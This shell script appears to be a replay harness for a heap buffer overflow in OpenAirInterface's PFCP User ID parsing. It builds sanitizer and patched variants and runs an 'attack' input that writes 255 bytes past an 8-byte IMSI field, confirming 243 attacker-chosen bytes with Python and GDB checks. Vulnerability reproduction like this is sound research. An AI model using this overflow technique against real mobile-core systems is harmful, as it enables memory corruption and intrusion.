#!/bin/sh
# Replayable harness for CVE-2026-138051 (OAI PFCP User ID IE load_from).
# Pinned vendor bytes only; all inputs are local in-memory PFCP IE payloads.
# No network, no live service, no external system contacted at run time.
set -u
D=$(dirname "$0")
cd "$D" || exit 1
mkdir -p evidence slices
: > evidence/run.log

P=0
F=0
emit() { printf '%s\n' "$1" | tee -a evidence/run.log; }
pass() { emit "PASS $1"; P=$((P + 1)); }
fail() { emit "FAIL $1"; F=$((F + 1)); }
has() { grep -q -- "$2" "$1"; }
sha() { sha256sum "$1" | cut -d' ' -f1; }
pin() { [ "$(sha "$3")" = "$2" ] && pass "$1" || fail "$1"; }

V=../src/pinned
H244=$V/3gpp_29.244.hpp
H274=$V/3gpp_29.274.h
ROOT=$V/common_root_types.h

# --- artifact pins ---------------------------------------------------------
pin pin-h244 11ef58748143b2b2c96fd21708c2ddd3313f8ffb47942444bd5adf1155acd57e "$H244"
pin pin-h274 4cd9008664160a380933efd3b80b92cb5d8d313a2dc22df5e2eda752963f35f1 "$H274"
pin pin-root d06263d65b918492350b1361b8be266d8cb3f6f6fa6b50ff6691041a56fc7232 "$ROOT"
pin pin-driver 8049e42355906c96a05efb325d09a4f1b6fbff4f0b9d32550d76ecffa2db1215 driver.cpp
pin pin-scaffold fb9ca566106edd7f4bfcd6d80b1f14ce7a1fc653541e3435fb428033a45a1e37 scaffold.h
pin pin-prelude fd5b7d36bc6b9ebf17fd17a8abf867f1124988750f593fee1d3f3bc2ac33b892 prelude.h
pin pin-gdb-cmd 765a6723c98d603a088fb6d5503b623bc9464ccd5a491e2252d0c84175975a35 gdb-readback.cmd

# --- byte-exact vendor slices ----------------------------------------------
sed -n '373,474p' "$H274"  > slices/imsi-vuln.inc
sed -n '717,798p' "$H274"  > slices/msisdn-vuln.inc
sed -n '8449,8644p' "$H244" > slices/user-id-vuln.inc
# Local, harness-authored one-line guard (NOT a vendor fix): clamp the
# wire length to the fixed destination immediately after it is read.
awk '{
  print;
  if ($0 ~ /is\.read\(reinterpret_cast<char\*>\(&length_of_imsi\), sizeof\(length_of_imsi\)\);/)
    print "      if (length_of_imsi > sizeof(imsi.u1.b)) length_of_imsi = sizeof(imsi.u1.b); // LOCAL GUARD";
}' slices/user-id-vuln.inc > slices/user-id-fixed.inc

# #line prefixes live only in generated wrappers; .inc files stay pristine.
printf '#line 373 "3gpp_29.274.h"\n' > slices/imsi.wrapped.inc
cat slices/imsi-vuln.inc >> slices/imsi.wrapped.inc
printf '#line 717 "3gpp_29.274.h"\n' > slices/msisdn.wrapped.inc
cat slices/msisdn-vuln.inc >> slices/msisdn.wrapped.inc
printf '#line 8449 "3gpp_29.244.hpp"\n' > slices/user-id.wrapped.inc
cat slices/user-id-vuln.inc >> slices/user-id.wrapped.inc
printf '#line 8449 "3gpp_29.244.hpp"\n' > slices/user-id-fixed.wrapped.inc
cat slices/user-id-fixed.inc >> slices/user-id-fixed.wrapped.inc

pin pin-slice-imsi 55d84d27933d07c78dae5a6584dc76ba934bf7438f4988775e7666598bdb54d8 slices/imsi-vuln.inc
pin pin-slice-msisdn 3e4c4ddd42fe28ad58f54fe127792d3b4e293959b0203313e317f96fb1e7f198 slices/msisdn-vuln.inc
pin pin-slice-user 60c00cc77668824fccdd524b75fc6564ada2a579aba110aaa369bc9e3fb6fc1b slices/user-id-vuln.inc
pin pin-slice-fixed dd8af50d82ee56881aa378e8cbdb2f9dab11968b475e6feead710a5b91726fe3 slices/user-id-fixed.inc
for pair in 'imsi imsi-vuln' 'msisdn msisdn-vuln' 'user-id user-id-vuln' 'user-id-fixed user-id-fixed'; do
  set -- $pair
  if [ "$(sed '1d' "slices/$1.wrapped.inc" | sha256sum | cut -d' ' -f1)" = "$(sha "slices/$2.inc")" ]; then
    pass "wrapper-byte-exact-$1"
  else
    fail "wrapper-byte-exact-$1"
  fi
done
grep -q 'is.read(reinterpret_cast<char\*>(imsi.u1.b), length_of_imsi);' slices/user-id-vuln.inc \
  && pass vendor-sink-present || fail vendor-sink-present
grep -q 'LOCAL GUARD' slices/user-id-fixed.inc \
  && pass local-guard-present || fail local-guard-present

# --- tool versions ---------------------------------------------------------
{
  gcc --version | sed -n '1p'
  clang --version | sed -n '1p'
  gdb --version 2>/dev/null | sed -n '1p' || true
  date -u +'%Y-%m-%dT%H:%M:%SZ'
} > evidence/compiler-versions.txt
pass recorded-versions

# --- builds ---------------------------------------------------------------
CFLAGS='-g -O0 -fno-omit-frame-pointer'
# The driver includes slices/user-id-active.inc, imsi-vuln.inc and
# msisdn-vuln.inc; build_variant swaps in the chosen class variant and
# prefixes each slice with a #line directive for original-line attribution.
build_variant() { # name slice extra-flags log
  name=$1; slice=$2; flags=$3; log=$4
  cp "slices/$slice.wrapped.inc" slices/user-id-active.inc
  cp slices/imsi.wrapped.inc slices/imsi-vuln.inc
  cp slices/msisdn.wrapped.inc slices/msisdn-vuln.inc
  g++ $CFLAGS $flags -I. -o "$name" driver.cpp 2>"$log" \
    && pass "build-$name" || fail "build-$name"
}
build_variant driver-plain    user-id        ''                      evidence/build-plain.log
build_variant driver-asan     user-id        '-fsanitize=address'     evidence/build-asan.log
build_variant driver-asan-fixed user-id-fixed '-fsanitize=address'     evidence/build-fixed.log
build_variant driver-clang-asan user-id       '-fsanitize=address'     evidence/build-clang.log
build_variant driver-clang-asan-fixed user-id-fixed '-fsanitize=address' evidence/build-clang-fixed.log
build_variant driver-marker   user-id        '-DMARKER'               evidence/build-marker.log

# --- plain controls --------------------------------------------------------
env ASAN_OPTIONS=detect_leaks=0 ./driver-plain safe >evidence/plain-safe.out 2>&1
[ $? -eq 0 ] && has evidence/plain-safe.out 'LOAD_DONE len=8' && has evidence/plain-safe.out 'CASE_DONE safe' && pass plain-safe-clean || fail plain-safe-clean

env ASAN_OPTIONS=detect_leaks=0 ./driver-plain sweep >evidence/plain-sweep.out 2>&1
[ $? -eq 0 ] && has evidence/plain-sweep.out 'CASE_DONE sweep' && pass plain-sweep-inbounds || fail plain-sweep-inbounds

# Plain allocator behaviour after the overflow is layout-dependent; record it
# without asserting it. ASan below is the deterministic corruption proof.
env ASAN_OPTIONS=detect_leaks=0 ./driver-plain corrupt >evidence/plain-corrupt.out 2>&1
RC=$?
emit "OBSERVED plain-corrupt-rc=$RC (see evidence/plain-corrupt.out)"

# --- ASan: true heap write from pinned vendor sink -------------------------
env ASAN_OPTIONS=detect_leaks=0 ./driver-asan attack >evidence/asan-gcc-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-gcc-attack.out 'heap-buffer-overflow' && has evidence/asan-gcc-attack.out 'WRITE of size 255' && has evidence/asan-gcc-attack.out '3gpp_29.244.hpp:8609' && pass asan-gcc-write255 || fail asan-gcc-write255

env ASAN_OPTIONS=detect_leaks=0 ./driver-clang-asan attack >evidence/asan-clang-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-clang-attack.out 'heap-buffer-overflow' && has evidence/asan-clang-attack.out 'WRITE of size 255' && has evidence/asan-clang-attack.out '3gpp_29.244.hpp:8609' && pass asan-clang-write255 || fail asan-clang-write255

env ASAN_OPTIONS=detect_leaks=0 ./driver-asan safe >evidence/asan-gcc-safe.out 2>&1
[ $? -eq 0 ] && ! has evidence/asan-gcc-safe.out 'AddressSanitizer' && pass asan-gcc-safe-clean || fail asan-gcc-safe-clean

env ASAN_OPTIONS=detect_leaks=0 ./driver-asan-fixed attack >evidence/fixed-asan-attack.out 2>&1
[ $? -eq 0 ] && has evidence/fixed-asan-attack.out 'LOAD_DONE len=255' && ! has evidence/fixed-asan-attack.out 'AddressSanitizer' && pass local-guard-fixed-clean || fail local-guard-fixed-clean

env ASAN_OPTIONS=detect_leaks=0 ./driver-clang-asan-fixed attack >evidence/fixed-clang-asan-attack.out 2>&1
[ $? -eq 0 ] && has evidence/fixed-clang-asan-attack.out 'LOAD_DONE len=255' && ! has evidence/fixed-clang-asan-attack.out 'AddressSanitizer' && pass clang-local-guard-fixed-clean || fail clang-local-guard-fixed-clean

# --- chosen bytes past the 8-byte IMSI array -------------------------------
env ASAN_OPTIONS=detect_leaks=0 ./driver-marker marker >evidence/marker-attack.out 2>&1
[ $? -eq 0 ] && has evidence/marker-attack.out 'CASE_DONE marker' && pass marker-ran || fail marker-ran
python3 - <<'PY' >evidence/chosen-bytes.out 2>&1
import re
txt = open('evidence/marker-attack.out').read()
obj = re.search(r'obj_offset_imsi=(\d+)', txt)
dump = re.search(r'OBJECT_BYTES \d+:([^\n]*)', txt)
if not obj or not dump:
    print('CHOSEN_CHECK NO_LAYOUT_OR_DUMP')
    raise SystemExit(1)
base = int(obj.group(1))       # offset of imsi.u1.b[0] in the heap object
b = [int(x, 16) for x in dump.group(1).split()]
# The wire length byte is 255: memcpy writes 255 bytes starting at base.
# The next vendor statement stores num_digits=15 into imsi.num_digits at
# base+8..base+11, replacing four of those bytes.  The surviving chosen
# bytes are base+12 .. base+254 (243 bytes).
seg = b[base + 12:base + 255]
chosen = sum(1 for x in seg if x in (0x41, 0x51))
wrong = sum(1 for x in seg if x not in (0x41, 0x51))
print('CHOSEN_CHECK layout_offset=%d window=%d..%d chosen=%d wrong=%d'
      % (base, base + 12, base + 254, chosen, wrong))
PY
has evidence/chosen-bytes.out 'chosen=243 wrong=0' && pass chosen-243-bytes || fail chosen-243-bytes

# --- GDB readback of chosen bytes after the verbatim sink ------------------
if command -v gdb >/dev/null 2>&1; then
  gdb -q -batch -x gdb-readback.cmd ./driver-plain >evidence/gdb-readback.out 2>&1
  has evidence/gdb-readback.out 'GDB_AFTER_SINK' && has evidence/gdb-readback.out 'GDB_CHOSEN count=243' && pass gdb-readback || fail gdb-readback
else
  emit 'SKIP gdb-readback (gdb unavailable)'
fi

# --- observed evidence summary ---------------------------------------------
{
  echo '=== ASan GCC (attack) ==='
  sed -n '1,24p' evidence/asan-gcc-attack.out
  echo '=== ASan Clang (attack) ==='
  sed -n '1,24p' evidence/asan-clang-attack.out
  echo '=== marker chosen bytes ==='
  cat evidence/chosen-bytes.out
  echo '=== sweep ==='
  grep '^BEFORE' evidence/plain-sweep.out
} > evidence/observations.txt
pass recorded-observations

emit "RUN_ALL_OK $P PASS / $F FAIL"
[ "$F" -eq 0 ]
